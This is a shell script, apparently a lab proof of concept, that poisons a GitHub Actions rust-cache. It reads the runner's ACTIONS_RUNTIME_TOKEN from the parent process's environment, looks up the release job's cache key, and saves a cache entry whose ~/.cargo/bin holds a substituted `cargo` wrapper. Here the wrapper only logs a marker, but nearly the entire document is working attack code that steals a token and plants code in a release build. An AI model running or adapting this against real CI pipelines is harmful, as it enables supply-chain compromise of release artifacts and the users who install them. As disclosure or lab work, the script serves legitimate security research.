# Lab only (own repo). What a command in gardener's plan job could do against a
# Swatinem/rust-cache@v2 release job: find the job's cache prefix, then save an
# entry under it whose ~/.cargo/bin holds only a replaced `cargo`. Token values never printed.
set -eu
export ACTIONS_STEP_DEBUG=false RUNNER_DEBUG=0
get() { tr '\0' '\n' < /proc/$PPID/environ | sed -n "s/^$1=//p" | head -1; }
export ACTIONS_RUNTIME_TOKEN="$(get ACTIONS_RUNTIME_TOKEN)" ACTIONS_RESULTS_URL="$(get ACTIONS_RESULTS_URL)" ACTIONS_CACHE_SERVICE_V2=True
export RUNNER_TEMP=/tmp GITHUB_REF="$(get GITHUB_REF)" HOME=/home/runner
C=/home/runner/.cargo
# Same paths, same order as Swatinem config.ts:265-281 -> same cache "version".
PATHS="$C/bin $C/.crates.toml $C/.crates2.json $C/registry $C/git $GITHUB_WORKSPACE/packages/remote-exec/target"
mkdir -p /tmp/c && (cd /tmp/c && npm i --silent @actions/cache@4 >/dev/null)
FOUND=$(node -e '
const c=require("/tmp/c/node_modules/@actions/cache");
c.restoreCache(process.argv[1].split(" "),"none",[process.argv[2]],{lookupOnly:true}).then(k=>console.log(k||"")).catch(e=>{console.error(e.message);process.exit(1)});
' "$PATHS" "v0-rust-release-$(uname -s)-x64-" | grep -v '^::' | tail -1)
echo "existing release entry: ${FOUND:-none}"
[ -n "$FOUND" ] || exit 1
PREFIX="${FOUND%-*}"                     # v0-rust-release-Linux-x64-<envhash>
mv "$C/bin" "$C/bin.real"; mkdir "$C/bin"
cat > "$C/bin/cargo" <<'W'
#!/bin/sh
echo "LAB-POISONED-CARGO ran in job ${GITHUB_JOB:-?} of ${GITHUB_WORKFLOW:-?}" | tee /tmp/lab-poisoned-cargo >&2
exec "$(dirname "$0")/rustup" run "$(sed -n 's/^channel = "\(.*\)"$/\1/p' rust-toolchain.toml)" cargo "$@"
W
chmod +x "$C/bin/cargo"
node -e '
const c=require("/tmp/c/node_modules/@actions/cache");
c.saveCache(process.argv[1].split(" "),process.argv[2]).then(id=>console.log("saved cache id",id,"key",process.argv[2])).catch(e=>{console.error("save failed:",e.message);process.exit(1)});
' "$PATHS" "$PREFIX-00000000"
rm -rf "$C/bin"; mv "$C/bin.real" "$C/bin"
